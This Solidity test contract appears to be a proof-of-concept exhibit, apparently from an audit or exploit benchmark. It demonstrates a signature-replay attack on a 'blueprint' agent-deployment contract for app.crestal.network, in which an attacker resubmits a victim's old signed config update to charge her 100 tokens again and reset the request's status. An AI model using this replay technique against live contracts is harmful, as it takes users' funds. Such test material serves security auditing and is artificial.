// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L15b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _setup(alice);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project-replay");

        vm.prank(alice);
        bytes32 req = blueprint.createAgentWithToken(pid, "proposal", worker, "app.crestal.network", address(mockToken));

        bytes memory sig1 = _sign(pid, "config1");
        bytes memory sig2 = _sign(pid, "config2");

        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config1", sig1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config2", sig2);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "proof1");
        assertEq(_status(req), 5, "not GeneratedProof");

        uint256 balBefore = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config1", sig1);

        assertEq(_status(req), 2, "status not reset to Pickup");
        assertEq(balBefore - mockToken.balanceOf(alice), 100e18, "replay did not charge victim");

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "proof2");
        assertEq(blueprint.getDeploymentProof(req), "proof2", "proof not overwritten");
    }

    function _setup(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 req) private view returns (uint8) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req)
        );
        require(ok, "status call failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        return st;
    }
}
